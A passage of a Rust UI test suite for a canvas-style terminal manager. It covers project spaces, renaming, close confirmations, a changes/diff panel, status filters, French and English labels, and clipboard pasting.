    click_at(&mut h, at);
    steps(&mut h, 3);
    assert_ne!(h.state().world.space.as_deref(), Some("p-p1"));
}

#[test]
fn a_new_terminal_opens_in_the_open_project() {
    let dir = temp_dir("space-new-card");
    let mut h = harness(&dir);
    let rect = Rect::from_min_size(Pos2::ZERO, Vec2::new(1200.0, 800.0));
    add_project(&mut h, "api", rect);
    steps(&mut h, 2);
    h.get_by_label(&project_row("api")).click();
    steps(&mut h, 3);
    ctrl_shift(&h, Key::N);
    steps(&mut h, 45);
    let app = h.state();
    let card = app.world.cards.last().expect("terminal created");
    assert!(app.world.shows_card(card), "visible in the open space");
    assert_eq!(app.world.project_of(card).map(|p| p.id.as_str()), Some("p-api"));
}

#[test]
fn going_to_a_hidden_terminal_opens_its_project() {
    let dir = temp_dir("space-jump");
    let mut h = harness(&dir);
    add_project(&mut h, "api", Rect::from_min_size(Pos2::ZERO, Vec2::new(1200.0, 800.0)));
    add_project(&mut h, "infra", Rect::from_min_size(pos2(9_000.0, 9_000.0), Vec2::new(1200.0, 800.0)));
    let target = add_card(&mut h, "deploy", pos2(9_100.0, 9_100.0));
    steps(&mut h, 2);
    h.get_by_label(&project_row("api")).click();
    steps(&mut h, 3);
    ctrl_shift(&h, Key::P);
    steps(&mut h, 2);
    h.event(egui::Event::Text("deploy".into()));
    steps(&mut h, 2);
    h.key_press(Key::Enter);
    steps(&mut h, 45);
    let app = h.state();
    assert_eq!(app.world.space.as_deref(), Some("p-infra"));
    assert_eq!(app.world.focused.as_deref(), Some(target.as_str()));
}

#[test]
fn the_open_project_survives_a_restart() {
    let dir = temp_dir("space-restart");
    {
        let mut h = harness(&dir);
        add_project(&mut h, "api", Rect::from_min_size(Pos2::ZERO, Vec2::new(1200.0, 800.0)));
        add_project(&mut h, "infra", Rect::from_min_size(pos2(9_000.0, 9_000.0), Vec2::new(1200.0, 800.0)));
        steps(&mut h, 2);
        h.get_by_label(&project_row("infra")).click();
        steps(&mut h, 3);
        h.state_mut().save_now();
    }
    let mut h = harness(&dir);
    steps(&mut h, 2);
    assert_eq!(h.state().world.space.as_deref(), Some("p-infra"));
    std::fs::remove_dir_all(dir).unwrap();
}

fn double_click_project_title(h: &mut Harness<'_, App>, id: &str) {
    let p = widget_rect(h, &project_title(&project_name(h, id))).center();
    for _ in 0..2 {
        h.drag_at(p);
        h.step();
        h.drop_at(p);
        h.step();
    }
    steps(h, 3);
}

fn project_name(h: &Harness<'_, App>, id: &str) -> String {
    h.state().world.project(id).unwrap().name.clone()
}

#[test]
fn double_click_on_project_title_renames_it_in_place() {
    let dir = temp_dir("rename-project");
    let mut h = harness(&dir);
    let rect = Rect::from_min_size(pos2(-400.0, -200.0), Vec2::new(900.0, 500.0));
    let id = add_project(&mut h, "Project 1", rect);
    steps(&mut h, 2);
    double_click_project_title(&mut h, &id);
    // The whole name is selected: typing replaces it.
    h.event(egui::Event::Text("Backend".into()));
    steps(&mut h, 2);
    h.key_press(Key::Enter);
    steps(&mut h, 3);
    assert_eq!(project_name(&h, &id), "Backend");
    assert!(h.state().world.cards.is_empty(), "the double-click does not create a terminal");
}

#[test]
fn escape_cancels_and_clicking_elsewhere_keeps_the_new_name() {
    let dir = temp_dir("rename-cancel");
    let mut h = harness(&dir);
    let rect = Rect::from_min_size(pos2(-400.0, -200.0), Vec2::new(900.0, 500.0));
    let id = add_project(&mut h, "Original", rect);
    steps(&mut h, 2);

    double_click_project_title(&mut h, &id);
    h.event(egui::Event::Text("Discarded".into()));
    steps(&mut h, 2);
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    assert_eq!(project_name(&h, &id), "Original");

    steps(&mut h, 30); // otherwise the two double-clicks make a triple-click
    double_click_project_title(&mut h, &id);
    assert!(h.state().projects_editing(), "the second double-click starts editing");
    h.event(egui::Event::Text("Kept".into()));
    steps(&mut h, 2);
    let elsewhere = h.state().room().max - Vec2::new(400.0, 300.0);
    h.drag_at(elsewhere);
    h.step();
    h.drop_at(elsewhere);
    steps(&mut h, 3);
    assert_eq!(project_name(&h, &id), "Kept");
}

#[test]
fn typing_a_project_name_never_reaches_the_focused_terminal() {
    let dir = temp_dir("rename-focus");
    let mut h = harness(&dir);
    let rect = Rect::from_min_size(pos2(-400.0, -200.0), Vec2::new(900.0, 500.0));
    let id = add_project(&mut h, "P", rect);
    let card = add_card(&mut h, "t", pos2(2000.0, 0.0));
    h.state_mut().dispatch(vec![Event::FocusCard(card)]);
    steps(&mut h, 2);
    double_click_project_title(&mut h, &id);
    h.event(egui::Event::Text("Name".into()));
    steps(&mut h, 2);
    h.key_press(Key::Enter);
    steps(&mut h, 3);
    assert_eq!(project_name(&h, &id), "Name");
}

fn click_at(h: &mut Harness<'_, App>, p: Pos2) {
    h.hover_at(p);
    h.step();
    h.drag_at(p);
    h.step();
    h.drop_at(p);
    steps(h, 3);
}

/// Center of the card's × button (square at the right of the title bar).
fn close_button(h: &Harness<'_, App>, id: &str) -> Pos2 {
    let r = screen_of(h, id);
    let side = tcanvas::features::terminal_card::TITLE_H;
    pos2(r.max.x - side / 2.0, r.min.y + side / 2.0)
}

#[test]
fn close_button_asks_before_closing() {
    let dir = temp_dir("close-button");
    let mut h = harness(&dir);
    let id = add_card(&mut h, "api", pos2(-300.0, -200.0));
    steps(&mut h, 2);

    let at = close_button(&h, &id);
    click_at(&mut h, at);
    assert!(h.query_by_label("Fermer « api » ?").is_some(), "confirmation shown");
    h.get_by_label("Annuler").click();
    steps(&mut h, 3);
    assert!(h.state().world.card(&id).is_some(), "Cancel keeps the terminal");

    let at = close_button(&h, &id);
    click_at(&mut h, at);
    h.get_by_label("Fermer").click();
    steps(&mut h, 3);
    assert!(h.state().world.card(&id).is_none(), "Close removes the terminal");
}

#[test]
fn ctrl_shift_w_closes_the_focused_terminal_after_confirmation() {
    let dir = temp_dir("close-shortcut");
    let mut h = harness(&dir);
    let keep = add_card(&mut h, "kept", pos2(-900.0, 0.0));
    let id = add_card(&mut h, "disposable", pos2(200.0, 0.0));
    h.state_mut().dispatch(vec![Event::FocusCard(id.clone())]);
    steps(&mut h, 2);

    ctrl_shift(&h, Key::W);
    steps(&mut h, 3);
    assert!(h.query_by_label("Fermer « disposable » ?").is_some());
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    assert!(h.state().world.card(&id).is_some(), "Escape cancels");

    ctrl_shift(&h, Key::W);
    steps(&mut h, 3);
    h.key_press(Key::Enter);
    steps(&mut h, 3);
    assert!(h.state().world.card(&id).is_none(), "Enter confirms");
    assert!(h.state().world.card(&keep).is_some(), "only the focused terminal is closed");
}

#[test]
fn ctrl_shift_w_without_focus_does_nothing() {
    let dir = temp_dir("close-nofocus");
    let mut h = harness(&dir);
    add_card(&mut h, "x", Pos2::ZERO);
    steps(&mut h, 2);
    ctrl_shift(&h, Key::W);
    steps(&mut h, 3);
    assert!(h.query_by_label_contains("Fermer «").is_none());
    assert_eq!(h.state().world.cards.len(), 1);
}

#[test]
fn closing_the_project_is_in_its_menu_and_asks_first() {
    let dir = temp_dir("close-group");
    let mut h = harness(&dir);
    let rect = Rect::from_min_size(pos2(-600.0, -300.0), Vec2::new(1300.0, 500.0));
    let group = add_project(&mut h, "disposable", rect);
    let inside_a = add_card(&mut h, "a", pos2(-550.0, -250.0));
    let inside_b = add_card(&mut h, "b", pos2(100.0, -250.0));
    let other = add_project(&mut h, "other", Rect::from_min_size(pos2(2000.0, 0.0), Vec2::splat(600.0)));
    let outside = add_card(&mut h, "outside", pos2(2050.0, 50.0));
    h.state_mut().dispatch(vec![Event::AddWire(group.clone(), other.clone())]);
    steps(&mut h, 2);

    ask_to_close(&mut h, "disposable");
    assert!(h.query_by_label("Fermer le projet « disposable » ?").is_some(), "confirmation shown");
    h.get_by_label("Annuler").click();
    steps(&mut h, 3);
    assert_eq!(h.state().world.cards.len(), 3);

    ask_to_close(&mut h, "disposable");
    h.get_by_label("Tout fermer").click();
    steps(&mut h, 3);
    let app = h.state();
    assert!(app.world.project(&group).is_none(), "group removed");
    assert!(app.world.card(&inside_a).is_none() && app.world.card(&inside_b).is_none(), "group terminals closed");
    assert!(app.world.card(&outside).is_some(), "the other group's terminal remains");
    assert_eq!(app.world.space.as_deref(), Some(other.as_str()), "its neighbor opens");
    assert!(app.world.wires.is_empty(), "the closed group's wires disappear");
}

fn cursor(h: &Harness<'_, App>) -> egui::CursorIcon {
    h.output().platform_output.cursor_icon
}

// --- Terminals changing groups -----------------------------------------------------------------

fn group_of(h: &Harness<'_, App>, card: &str) -> Option<String> {
    h.state().world.card(card).unwrap().project.clone()
}

fn right_click_at(h: &mut Harness<'_, App>, p: Pos2) {
    h.hover_at(p);
    h.step();
    for pressed in [true, false] {
        h.event(egui::Event::PointerButton { pos: p, button: egui::PointerButton::Secondary, pressed, modifiers: Modifiers::NONE });
        h.step();
    }
    steps(h, 2);
}

#[test]
fn move_to_menu_sends_a_terminal_to_another_group_from_its_space() {
    let dir = temp_dir("group-menu");
    let mut h = harness(&dir);
    add_project(&mut h, "api", Rect::from_min_size(Pos2::ZERO, Vec2::new(1400.0, 500.0)));
    add_project(&mut h, "web", Rect::from_min_size(pos2(9000.0, 0.0), Vec2::new(800.0, 500.0)));
    let a = add_card(&mut h, "a", pos2(40.0, 40.0));
    add_card(&mut h, "w", pos2(9040.0, 40.0));
    steps(&mut h, 2);
    h.get_by_label(&project_row("api")).click();
    steps(&mut h, 45);

    let title = screen_of(&h, &a).min + Vec2::new(150.0, 8.0);
    right_click_at(&mut h, title);
    h.get_by_label("Déplacer vers").click();
    steps(&mut h, 2);
    h.get_by_label("web").click();
    steps(&mut h, 3);
    assert_eq!(group_of(&h, &a).as_deref(), Some("p-web"));
    assert!(h.state().world.project("p-web").unwrap().tiles.contains(&a), "in web's tiles");
    assert!(h.query_by_label("Fermer le terminal a").is_none(), "it left the open space");
    // The toast says where it went; a click takes you there.
    h.get_by_label("Déplacé vers « web »").click();
    steps(&mut h, 45);
    assert_eq!(h.state().world.space.as_deref(), Some("p-web"));
    assert_eq!(h.state().world.focused.as_deref(), Some(a.as_str()));
}

// --- Linked folder and "Changes" panel -------------------------------------------------------

fn changes(key: &str, files: &[(&str, u64)]) -> AgentEvent {
    AgentEvent::Changes(protocol::ChangeSet {
        key: key.into(),
        root: Some("/home/me/api".into()),
        git: true,
        branch: Some("main".into()),
        detached: false,
        error: None,
        files: files
            .iter()
            .map(|(path, mtime)| protocol::FileChange { path: (*path).into(), kind: protocol::ChangeKind::Modified, added: Some(3), removed: Some(1), mtime: *mtime, binary: false })
            .collect(),
        truncated: false,
        commits: vec![],
        repos: vec![],
        repos_omitted: 0,
        repos_held: vec![],
        watched: None,
        place: None,
    })
}

/// The diff git gives of `path` for these lines, from line 1.
fn diff_of(path: &str, lines: &str) -> String {
    let count = |side: char| lines.lines().filter(|l| l.starts_with([' ', side])).count();
    format!("diff --git a/{path} b/{path}\nindex 1..2 100644\n--- a/{path}\n+++ b/{path}\n@@ -1,{} +1,{} @@\n{lines}", count('-'), count('+'))
}

fn diff_requests(h: &Harness<'_, App>) -> Vec<String> {
    h.state()
        .agent_sent()
        .iter()
        .filter_map(|c| match c {
            protocol::AgentCmd::Diff { file, .. } => Some(file.clone()),
            _ => None,
        })
        .collect()
}

#[test]
fn linking_a_folder_from_the_header_opens_new_terminals_there_and_watches_it() {
    let dir = temp_dir("link-folder");
    let mut h = harness(&dir);
    add_project(&mut h, "api", Rect::from_min_size(Pos2::ZERO, Vec2::new(1400.0, 500.0)));
    let a = add_card(&mut h, "a", pos2(40.0, 40.0));
    h.state_mut().world.card_mut(&a).unwrap().cwd = Some("/home/me/code/api".into());
    steps(&mut h, 3);

    // The picker opens on the group terminal's folder and asks the agent for it.
    h.get_by_label("Dossier du projet api").click();
    steps(&mut h, 2);
    assert_eq!(h.state().agent_sent().last(), Some(&protocol::AgentCmd::ListDir { path: "/home/me/code/api".into() }));
    let listing = |path: &str, dirs: &[(&str, bool)]| {
        Event::Agent(AgentEvent::DirListing(protocol::DirListing {
            request: path.into(),
            path: Some(path.into()),
            parent: Some("/home/me/code".into()),
            git: path.ends_with("web"),
            worktree: false,
            held: false,
            dirs: dirs.iter().map(|(n, g)| protocol::DirEntry { name: (*n).into(), git: *g, worktree: false }).collect(),
            error: None,
        }))
    };
    h.state_mut().dispatch(vec![listing("/home/me/code/api", &[("docs", false), ("web", true)])]);
    steps(&mut h, 2);
    assert!(h.query_by_label(&(i18n::t().open_folder_a11y)("docs")).is_some(), "subfolders listed");
    assert!(h.query_by_label("Récents :").is_some(), "shortcuts to recent folders");

    // Enter "web" (git repo), then link it.
    h.get_by_label(&(i18n::t().open_folder_a11y)("web")).click();
    steps(&mut h, 2);
    assert_eq!(h.state().agent_sent().last(), Some(&protocol::AgentCmd::ListDir { path: "/home/me/code/api/web".into() }));
    h.state_mut().dispatch(vec![listing("/home/me/code/api/web", &[])]);
    steps(&mut h, 2);
    assert!(h.query_by_label("dépôt git").is_some());
    h.get_by_label("Lier ce dossier").click();
    steps(&mut h, 3);
    assert!(!h.state().projects_editing(), "picker closed");
    let linked = "/home/me/code/api/web";
    assert_eq!(h.state().world.project("p-api").unwrap().cwd.as_deref(), Some(linked));
    assert!(h.state().agent_sent().contains(&protocol::AgentCmd::Watch { key: "p-api".into(), path: linked.into() }), "the agent watches the folder");

    // A terminal created in the group starts in that folder.
    h.get_by_label("Terminal").click();
    steps(&mut h, 3);
    let card = h.state().world.cards.last().unwrap().clone();
    assert_ne!(card.id, a, "terminal created");
    assert_eq!((card.cwd.as_deref(), card.project.as_deref()), (Some(linked), Some("p-api")));
}

#[test]
fn changes_panel_follows_the_ai_and_shows_diffs() {
    let dir = temp_dir("changes-panel");
    let mut h = harness(&dir);
    add_project(&mut h, "api", Rect::from_min_size(Pos2::ZERO, Vec2::new(1400.0, 500.0)));
    h.state_mut().world.projects[0].cwd = Some("~/api".into());
    add_card(&mut h, "a", pos2(40.0, 40.0));
    steps(&mut h, 2);
    h.get_by_label(&project_row("api")).click();
    steps(&mut h, 3);
    let now = tcanvas::shell::world::unix_now();
    h.state_mut().dispatch(vec![Event::Agent(changes("p-api", &[("src/old.rs", now - 600), ("src/main.rs", now - 1)]))]);
    steps(&mut h, 40);
    // The drawer takes its room from the bottom: the tile gets shorter, its top stays.
    let card = h.state().world.cards[0].id.clone();
    let before = screen_of(&h, &card);

    h.get_by_label("Changements 2").click();
    steps(&mut h, 3);
    let after = screen_of(&h, &card);
    assert!(after.min == before.min && after.max.y < before.max.y - 100.0, "the tile makes room for the panel: {before:?} -> {after:?}");
    assert!(h.query_by_label("Fichier modifié src/main.rs").is_some() && h.query_by_label("Fichier modifié src/old.rs").is_some());
    assert!(h.query_by_label("main").is_some());
    // "Follow": the last touched file is shown automatically.
    assert_eq!(diff_requests(&h), vec!["src/main.rs"]);
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Diff { key: "p-api".into(), file: "src/main.rs".into(), text: diff_of("src/main.rs", "-old\n+new\n"), truncated: false, problem: None })]);
    steps(&mut h, 3);
    assert!(h.query_by_label("+new").is_some() && h.query_by_label("-old").is_some(), "diff shown");

    // Picking a file by hand stops following.
    h.get_by_label("Fichier modifié src/old.rs").click();
    steps(&mut h, 3);
    assert_eq!(diff_requests(&h).last().map(String::as_str), Some("src/old.rs"));
    assert!(!h.state().changes.follow);
    assert_eq!(h.state().changes.selected("p-api"), Some("src/old.rs"));

    // The panel state is saved; the tiles make room for it.
    assert!(h.state().world.changes_open);
    assert!(h.state().room().max.y < 900.0 - 44.0 - 300.0, "the tiles make room for the drawer");
    h.get_by_label("Changements 2").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("Fichier modifié src/main.rs").is_none(), "panel closed");
}

#[test]
fn the_interface_follows_the_system_language() {
    let dir = temp_dir("english");
    let mut h = harness_in(&dir, Lang::En);
    add_project(&mut h, "api", Rect::from_min_size(Pos2::ZERO, Vec2::new(1400.0, 500.0)));
    h.state_mut().world.projects[0].cwd = Some("~/api".into());
    add_card(&mut h, "a", pos2(40.0, 40.0));
    steps(&mut h, 2);
    assert!(h.query_by_label("Project").is_some() && h.query_by_label("Settings").is_some());
    h.get_by_label(&project_row("api")).click();
    steps(&mut h, 45);
    let now = tcanvas::shell::world::unix_now();
    h.state_mut().dispatch(vec![Event::Agent(changes("p-api", &[("src/main.rs", now - 1)]))]);
    steps(&mut h, 2);
    h.get_by_label("Changes 1").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("Follow").is_some() && h.query_by_label("Modified file src/main.rs").is_some());
    assert!(h.query_by_label("Suivre").is_none(), "no French left in the panel");
    // A problem reported by the agent is translated on the app side.
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Diff { key: "p-api".into(), file: "src/main.rs".into(), text: String::new(), truncated: false, problem: Some(protocol::Problem::NoDiff) })]);
    steps(&mut h, 3);
    assert!(h.query_by_label("No difference from HEAD.").is_some());
    h.get_by_label("Close terminal a").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("Close “a”?").is_some() && h.query_by_label("Cancel").is_some(), "confirmation dialog in English");
}

// --- Top bar filter ---------------------------------------------------------------------------

fn set_status(h: &mut Harness<'_, App>, id: &str, status: TermStatus) {
    let session = h.state().world.card(id).unwrap().session();
    let info = SessionInfo {
        session,
        status,
        command: None,
        cwd: None,
        last_exit: None,
        last_duration_secs: None,
        tail: vec![],
        agent_session_id: None,
        agent_transcript: None,
        last_prompt: None,
        agent_prompt_mark: None,
        agent_turn_mark: None,
        agent_prompt_head: None,
        agent_turn_head: None,
        waiting_for: None,
        background: false,
        message_to: None,
    };
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Session(info))]);
}

/// Real mouse click at a widget's center, while `tick` changes the state every frame.
fn click_label_while(h: &mut Harness<'_, App>, label: &str, mut tick: impl FnMut(&mut Harness<'_, App>, usize)) {
    let p = h.get_by_label_contains(label).rect().center();
    for (k, pressed) in [None, Some(true), Some(false)].into_iter().enumerate() {
        h.event(egui::Event::PointerMoved(p));
        if let Some(pressed) = pressed {
            h.event(egui::Event::PointerButton { pos: p, button: egui::PointerButton::Primary, pressed, modifiers: Modifiers::NONE });
        }
        tick(h, k);
        h.step();
    }
}

#[test]
fn status_filter_dims_the_other_terminals_until_it_is_cleared() {
    let dir = temp_dir("filter-status");
    let mut h = harness(&dir);
    let stuck = add_card(&mut h, "stuck", pos2(6000.0, 4000.0));
    let busy = add_card(&mut h, "busy", pos2(0.0, 0.0));
    let idle = add_card(&mut h, "calm", pos2(700.0, 0.0));
    set_status(&mut h, &stuck, TermStatus::Running);
    set_status(&mut h, &stuck, TermStatus::WaitingInput);
    set_status(&mut h, &idle, TermStatus::Idle);
    steps(&mut h, 3);

    // During the click, "busy" flips between running / idle (Claude at work): the bar does not move.
    let flip = |h: &mut Harness<'_, App>, k: usize| set_status(h, &busy, if k.is_multiple_of(2) { TermStatus::Running } else { TermStatus::Idle });
    click_label_while(&mut h, "1 en attente", flip);
    steps(&mut h, 45);
    let dimmed = |h: &Harness<'_, App>| h.state().world.cards.iter().map(|c| h.state().filters.dims(&h.state().world, c)).collect::<Vec<_>>();
    assert!(h.state().filters.is_active());
    screen_of(&h, &stuck);
    assert_eq!(dimmed(&h), [false, true, true], "the others are dimmed");
    assert!(h.query_by_label_contains("Effacer le filtre (1/3)").is_some(), "match count");

    // Clicking the chip again clears the filter: nothing is dimmed any more.
    click_label_while(&mut h, "1 en attente", flip);
    steps(&mut h, 45);
    assert!(!h.state().filters.is_active(), "filter cleared");
    assert_eq!(dimmed(&h), [false; 3]);
}

#[test]
fn clear_button_removes_the_text_filter_too() {
    let dir = temp_dir("filter-clear");
    let mut h = harness(&dir);
    add_card(&mut h, "api", pos2(0.0, 0.0));
    add_card(&mut h, "blog", pos2(3000.0, 0.0));
    steps(&mut h, 2);
    ctrl_shift(&h, Key::F);
    steps(&mut h, 2);
    h.event(egui::Event::Text("blog".into()));
    steps(&mut h, 2);
    h.key_press(Key::Enter);
    steps(&mut h, 45);
    let blog = h.state().world.cards[1].id.clone();
    screen_of(&h, &blog);
    h.get_by_label_contains("Effacer le filtre (1/2)").click();
    steps(&mut h, 45);
    assert!(!h.state().filters.is_active() && h.state().filters.text.is_empty());
}

// --- Opening a terminal in the open group ----------------------------------------------------

fn linked_groups(h: &mut Harness<'_, App>) {
    for (i, name) in ["api", "ai-screen-console", "billing", "site-web"].iter().enumerate() {
        let id = add_project(h, name, Rect::from_min_size(pos2(i as f32 * 5000.0, 0.0), Vec2::new(1400.0, 500.0)));
        h.state_mut().world.projects.iter_mut().find(|p| p.id == id).unwrap().cwd = Some(format!("/home/me/{name}"));
    }
}

#[test]
fn the_header_is_the_only_row_above_the_canvas_and_keeps_its_height() {
    let dir = temp_dir("header-height");
    let mut h = harness(&dir);
    linked_groups(&mut h);
    // Another project "writing": its row shows a pencil, and says so.
    let now = tcanvas::shell::world::unix_now();
    h.state_mut().world.file_activity.insert("p-site-web".into(), now);
    steps(&mut h, 2);
    h.get_by_label(&project_row("api")).click();
    for _ in 0..30 {
        h.step();
        assert!((h.state().room().min.y - 52.0).abs() <= 1.0, "52 points: {:?}", h.state().room());
        assert!((h.state().room().max.y - (900.0 - 44.0)).abs() <= 1.0, "then the status bar: {:?}", h.state().room());
    }
    assert!(h.query_by_label("Ouvrir le projet site-web, fichiers en cours d'écriture").is_some());
    let button = h.get_by_label("Terminal").rect();
    assert!(header_rect(&h).contains_rect(button), "\"Terminal\" visible at the top: {button:?}");
}

/// Icons are drawn: assistive tools read words only, and tell two buttons of one bar apart.
#[test]
fn button_names_are_words_without_symbols() {
    use egui::accesskit::Role;
    use egui_kittest::kittest::NodeT as _;
    for (lang, expected) in [
        (
            Lang::Fr,
            [
                "Terminal",
                "Projet",
                "Ouvrir le projet web, demande l'attention",
                "Projet lié web",
                "Lier à un projet",
                "Masquer la liste À vous",
                "Changements 0",
                "Tâches 4",
                "Agrandir le panneau",
                "Fermer le panneau",
                "Filtrer les terminaux",
                "Afficher les raccourcis clavier",
            ],
        ),
        (
            Lang::En,
            [
                "Terminal",
                "Project",
                "Open project web, needs attention",
                "Linked project web",
                "Link to a project",
                "Hide the Your turn list",
                "Changes 0",
                "Tasks 4",
                "Enlarge the panel",
                "Close the panel",
                "Filter the terminals",
                "Show the keyboard shortcuts",
            ],
        ),
    ] {
        let dir = temp_dir(&format!("button-names-{lang:?}"));
        let mut h = harness_in(&dir, lang);
        shop_group(&mut h);
        let shop = "p-shop".to_string();
        let web = add_project(&mut h, "web", Rect::from_min_size(pos2(9000.0, 0.0), Vec2::new(800.0, 500.0)));
        for n in 0..2 {
            let id = add_card(&mut h, &format!("build-{n}"), pos2(9010.0 + n as f32 * 10.0, 10.0));
            h.state_mut().world.card_mut(&id).unwrap().attention = true;
        }
        agent_hello(&mut h);
        h.state_mut().dispatch(vec![Event::AddWire(shop.clone(), web), shop_worktrees(&shop), task_board(&shop, shop_tasks()), Event::ToggleTasks, Event::ToggleChanges, Event::EnterSpace(shop)]);
        steps(&mut h, 4);
        let names: Vec<String> = h.query_all_by_role(Role::Button).filter_map(|n| n.accesskit_node().label().map(|l| l.to_string())).collect();
        for name in expected {
            assert_eq!(names.iter().filter(|n| *n == name).count(), 1, "{name}: {names:?}");
        }
        // Letters, digits and ordinary punctuation.
        let word = |c: char| c.is_alphanumeric() || c.is_whitespace() || "·•…’'«»“”\"#-_./(),:;+?!&~".contains(c);
        for name in &names {
            assert!(!name.trim().is_empty() && name.chars().all(word) && !name.starts_with('+'), "{name:?}");
        }
    }
}

#[test]
fn every_way_to_open_a_terminal_works_inside_an_open_group() {
    let dir = temp_dir("group-new-terminal");
    let mut h = harness(&dir);
    linked_groups(&mut h);
    // Every new terminal on screen, whatever the window: the grid.
    h.state_mut().world.settings.placement = tcanvas::features::settings::Placement::Grid;
    let first = add_card(&mut h, "first", pos2(40.0, 40.0));
    steps(&mut h, 2);
    h.get_by_label(&project_row("api")).click();
    steps(&mut h, 45);
    let count = |h: &Harness<'_, App>| h.state().world.members("p-api").count();
    let newest = |h: &Harness<'_, App>| h.state().world.cards.last().unwrap().clone();

    // 1. The header's button.
    h.get_by_label("Terminal").click();
    steps(&mut h, 45);
    assert_eq!(count(&h), 2);
    let card = newest(&h);
    assert_eq!(card.cwd.as_deref(), Some("/home/me/api"), "in the linked folder");
    let (first_rect, rect) = (screen_of(&h, &first), screen_of(&h, &card.id));
    assert!(rect.min.x > first_rect.max.x && !rect.intersects(first_rect), "beside it, without overlap");

    // 2. The project's menu, and 3. Ctrl+Shift+N: in the open group.
    h.get_by_label(&project_menu("api")).click();
    steps(&mut h, 3);
    h.get_by_label("Nouveau terminal ici").click();
    steps(&mut h, 45);
    ctrl_shift(&h, Key::N);
    steps(&mut h, 45);
    assert_eq!(count(&h), 4);
    let rects: Vec<Rect> = h.state().world.members("p-api").map(|c| screen_of(&h, &c.id)).collect();
    for i in 0..rects.len() {
        for j in i + 1..rects.len() {
            assert!(!rects[i].intersects(rects[j]), "overlap {i}/{j}");
        }
    }
    assert!(h.state().world.members("p-api").all(|c| h.state().world.shows_card(c)), "all visible in the space");
}

#[test]
fn an_empty_group_offers_to_open_a_terminal() {
    let dir = temp_dir("group-empty");
    let mut h = harness(&dir);
    linked_groups(&mut h);
    steps(&mut h, 2);
    h.get_by_label(&project_row("billing")).click();
    steps(&mut h, 45);
    h.get_by_label("Ouvrir un terminal").click();
    steps(&mut h, 45);
    let card = h.state().world.cards.last().expect("terminal created").clone();
    assert_eq!((card.project.as_deref(), card.cwd.as_deref()), (Some("p-billing"), Some("/home/me/billing")));
    assert!(h.query_by_label("Ouvrir un terminal").is_none(), "no longer empty: the big button disappears");
    assert_eq!(h.state().world.focused.as_deref(), Some(card.id.as_str()), "the keyboard goes to the new terminal");
}

// --- Mouse wheel: only what is under the pointer scrolls --------------------------------------

/// One wheel notch at `p`, then enough frames for the smooth scroll to finish.
fn wheel_at(h: &mut Harness<'_, App>, p: Pos2, dy: f32) {
    h.event(egui::Event::PointerMoved(p));
    h.step();
    h.event(egui::Event::MouseWheel { unit: egui::MouseWheelUnit::Point, delta: Vec2::new(0.0, dy), modifiers: Modifiers::NONE, phase: egui::TouchPhase::Move, source: egui::MouseWheelSource::Wheel });
    steps(h, 40);
}

// --- Nothing ever overlaps -------------------------------------------------------------------

#[test]
fn terminals_opened_in_a_group_never_overlap_and_leave_the_other_groups_alone() {
    let dir = temp_dir("no-overlap");
    let mut h = harness(&dir);
    // Each group has its own tiles: neither moves for the other.
    h.state_mut().world.settings.placement = tcanvas::features::settings::Placement::Grid;
    add_project(&mut h, "api", Rect::from_min_size(Pos2::ZERO, Vec2::new(600.0, 400.0)));
    add_project(&mut h, "web", Rect::from_min_size(pos2(700.0, 0.0), Vec2::new(600.0, 400.0)));
    add_card(&mut h, "a", pos2(40.0, 40.0));
    add_card(&mut h, "w", pos2(740.0, 40.0));
    let before = h.state().world.project("p-web").unwrap().tiles.clone();
    steps(&mut h, 3);
    for _ in 0..3 {
        h.get_by_label("Terminal").click();
        steps(&mut h, 45);
    }
    let world = &h.state().world;
    let rects: Vec<Rect> = world.members("p-api").map(|c| screen_of(&h, &c.id)).collect();
    assert_eq!(rects.len(), 4);
    for i in 0..rects.len() {
        for j in i + 1..rects.len() {
            assert!(!rects[i].intersects(rects[j]), "overlap {i}/{j}");
        }
    }
    assert_eq!(world.project("p-web").unwrap().tiles, before, "the other project's tiles do not change");
}

#[test]
fn one_click_on_a_project_opens_it_centered_even_after_wandering_off() {
    let dir = temp_dir("chip-one-click");
    let mut h = harness(&dir);
    add_project(&mut h, "api", Rect::from_min_size(Pos2::ZERO, Vec2::new(1400.0, 500.0)));
    add_project(&mut h, "web", Rect::from_min_size(pos2(9000.0, 0.0), Vec2::new(1400.0, 500.0)));
    add_card(&mut h, "a", pos2(40.0, 40.0));
    add_card(&mut h, "w", pos2(9040.0, 40.0));
    steps(&mut h, 2);
    h.get_by_label(&project_row("api")).click();
    steps(&mut h, 3);
    // Wander far off in api, switch to web, then a single click to go back to api.
    steps(&mut h, 2);
    h.get_by_label(&project_row("web")).click();
    steps(&mut h, 3);
    assert!(shows_project(&h, "p-web"));
    h.get_by_label(&project_row("api")).click();
    steps(&mut h, 3);
    assert!(shows_project(&h, "p-api"), "a single click: api, whole");
}

// --- Copy / paste and diffs ---------------------------------------------------

#[test]
fn terminal_clipboard_shortcuts_and_right_click_paste() {
    let dir = temp_dir("clipboard");
    let mut h = harness(&dir);
    h.state_mut().cards.set_clipboard(Box::new(tcanvas::features::terminal_card::FixedClipboard(Some("echo one\necho two".into()))));
    let id = add_card(&mut h, "api", Pos2::ZERO);
    h.state_mut().dispatch(vec![Event::FocusCard(id.clone())]);
    steps(&mut h, 2);

    // Ctrl+Shift+V pastes (and does not send ^V); Ctrl+Shift+C does not send ^C.
    ctrl_shift(&h, Key::V);
    ctrl_shift(&h, Key::C);
    steps(&mut h, 2);
    assert_eq!(h.state().cards.written(&id), b"echo one\recho two");

    // Right-click in the terminal: pastes too, without a menu.
    let body = screen_of(&h, &id).center();
    h.hover_at(body);
    h.step();
    h.event(egui::Event::PointerButton { pos: body, button: egui::PointerButton::Secondary, pressed: true, modifiers: Modifiers::NONE });
    h.step();
    h.event(egui::Event::PointerButton { pos: body, button: egui::PointerButton::Secondary, pressed: false, modifiers: Modifiers::NONE });
    steps(&mut h, 2);
    assert_eq!(h.state().cards.written(&id), b"echo one\recho twoecho one\recho two");
}

#[test]
fn pasting_an_image_pastes_the_path_of_a_saved_png() {
    let dir = temp_dir("paste-image");
    let mut h = harness(&dir);
    let pasted = dir.join("pasted");
    h.state_mut().cards.set_paste_dir(pasted.clone());
